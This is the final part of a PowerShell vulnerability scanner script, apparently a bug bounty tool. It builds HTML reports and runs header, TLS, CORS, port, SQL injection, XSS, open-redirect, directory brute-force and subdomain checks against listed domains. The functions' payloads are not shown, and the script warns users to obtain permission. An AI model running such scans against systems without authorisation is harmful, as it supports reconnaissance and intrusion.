            <div class="stat-card"><div class="number">$($Script:TotalRequests)</div><div class="label">HTTP Requests</div></div>
        </div>

        <h2>Detailed Findings</h2>
        $findingsHtml

        <div class="footer">
            <p>Bug Bounty Scanner v$($Script:VERSION) | Generated on $timestamp | Duration: $durationStr</p>
            <p style="margin-top:5px;color:#555;">Use responsibly. Only scan targets you have explicit permission to test.</p>
        </div>
    </div>
</body>
</html>
"@

    Set-Content -LiteralPath $OutputPath -Value $html -Encoding UTF8
    Write-Log "Report saved to: $OutputPath" -Color "Green"
}

# ---------- Main Scan Logic ----------

function Start-Scan {
    param([string]$Domain)
    Write-Log "=" * 60 -Color "Cyan"
    Write-Log "Starting scan for: $Domain" -Color "Cyan"
    Write-Log "=" * 60 -Color "Cyan"

    # Normalize domain
    if ($Domain -match "^https?://") {
        $parsed = [System.Uri]$Domain
        $DomainClean = $parsed.Host
    } else {
        $DomainClean = $Domain
    }

    $domainVulns = @()
    $httpUrl = "http://$DomainClean"
    $httpsUrl = "https://$DomainClean"

    # 1. Security Headers & Info Disclosure (HTTPS first, fallback HTTP)
    $headersResult = Invoke-HeaderScan -Url $httpsUrl -Domain $DomainClean
    if (-not $headersResult) {
        $headersResult = Invoke-HeaderScan -Url $httpUrl -Domain $DomainClean
    }
    if ($headersResult) { $domainVulns += $headersResult }

    # 2. SSL/TLS check
    $sslResult = Invoke-SSLScan -Domain $DomainClean
    if ($sslResult) { $domainVulns += $sslResult }

    # 3. CORS check
    $corsResult = Invoke-CORSCheck -Url $httpsUrl -Domain $DomainClean
    if (-not $corsResult) { $corsResult = Invoke-CORSCheck -Url $httpUrl -Domain $DomainClean }
    if ($corsResult) { $domainVulns += $corsResult }

    # 4. Port scan
    $openPorts = @($DomainClean | Test-CommonPorts)
    if (-not $NoPortScan) {
        $openPorts = Invoke-PortScan -Domain $DomainClean
    }

    # 5. SQL Injection
    $sqliResult = Invoke-SQLInjectionScan -Url "$httpsUrl?test=1" -Domain $DomainClean
    if ($sqliResult) { $domainVulns += $sqliResult }

    # 6. XSS
    $xssResult = Invoke-XSSScan -Url "$httpsUrl?test=1" -Domain $DomainClean
    if ($xssResult) { $domainVulns += $xssResult }

    # 7. Open Redirect
    $redirectResult = Invoke-OpenRedirectScan -Url "$httpsUrl?url=$DomainClean" -Domain $DomainClean
    if ($redirectResult) { $domainVulns += $redirectResult }

    # 8. Directory brute force
    if (-not $NoBruteForce) {
        $dirResult = Invoke-DirectoryBruteForce -Url $httpsUrl -Domain $DomainClean
        if (-not $dirResult) {
            $dirResult = Invoke-DirectoryBruteForce -Url $httpUrl -Domain $DomainClean
        }
        if ($dirResult) { $domainVulns += $dirResult }
    }

    # 9. Subdomain enumeration
    $subdomains = Invoke-SubdomainEnumeration -Domain $DomainClean

    # Add all to global vuln list
    $Script:Vulnerabilities += $domainVulns

    # Generate report for this domain
    $reportFile = Join-Path -Path $Output -ChildPath "report_$DomainClean.html"
    New-HTMLReport -Domain $DomainClean -Vulns $domainVulns -OutputPath $reportFile -OpenPortsCount $openPorts.Count -SubdomainsFound $subdomains.Count

    return [PSCustomObject]@{
        Domain = $DomainClean
        Vulnerabilities = $domainVulns
        OpenPorts = $openPorts
        Subdomains = $subdomains
        ReportFile = $reportFile
    }
}

function Test-CommonPorts {
    param([string]$Domain)
    # Placeholder for port scan integration
    return @()
}

# ---------- Execution ----------

Clear-Host
Write-Banner

# Setup output directory
if (-not (Test-Path -LiteralPath $Output)) {
    New-Item -ItemType Directory -Path $Output -Force | Out-Null
    Write-Log "Created output directory: $Output" -Color "Green"
}

# Validate targets
$targets = @()
if ($Target) { $targets = @($Target) }
elseif ($TargetList) {
    if (-not (Test-Path -LiteralPath $TargetList)) {
        Write-Log "Target list file not found: $TargetList" -Color "Red"
        exit 1
    }
    $targets = Get-Content $TargetList | Where-Object { $_.Trim() -ne "" }
}
else {
    Write-Log "No targets provided. Use -Target or -TargetList." -Color "Red"
    exit 1
}

Write-Log "Targets to scan: $($targets.Count)" -Color "Cyan"
Write-Log "Threads: $Threads | Port Scan: $(-not $NoPortScan) | Dir Bruteforce: $(-not $NoBruteForce)" -Color "Cyan"
Write-Log ""

$results = @()

foreach ($target in $targets) {
    Write-Log "Processing target: $target" -Color "Cyan"
    $result = Start-Scan -Domain $target.Trim()
    $results += $result
}

# ---------- Generate Summary Report ----------
Write-Log "=" * 60 -Color "Cyan"
Write-Log "SCAN COMPLETE" -Color "Green"
Write-Log "=" * 60 -Color "Cyan"

$totalVulns = $Script:Vulnerabilities.Count
$criticalCount = ($Script:Vulnerabilities | Where-Object { "$($_.Severity)" -eq "Critical" }).Count
$highCount = ($Script:Vulnerabilities | Where-Object { "$($_.Severity)" -eq "High" }).Count
$mediumCount = ($Script:Vulnerabilities | Where-Object { "$($_.Severity)" -eq "Medium" }).Count
$lowCount = ($Script:Vulnerabilities | Where-Object { "$($_.Severity)" -eq "Low" }).Count
$infoCount = ($Script:Vulnerabilities | Where-Object { "$($_.Severity)" -eq "Info" }).Count

Write-Log "Total Vulnerabilities Found: $totalVulns" -Color "White"
Write-Log "  Critical: $($criticalCount + 0) | High: $($highCount + 0) | Medium: $($mediumCount + 0) | Low: $($lowCount + 0) | Info: $($infoCount + 0)" -Color "Yellow"
Write-Log "Total HTTP Requests Made: $Script:TotalRequests" -Color "White"
Write-Log ""

foreach ($result in $results) {
    Write-Log "Report for $($result.Domain): $($result.ReportFile)" -Color "Green"
}

Write-Log ""
Write-Log "[*] All reports saved to: $Output" -Color "Cyan"
Write-Log "[!] Always have explicit permission before scanning any target." -Color "Red"
Write-Log ""
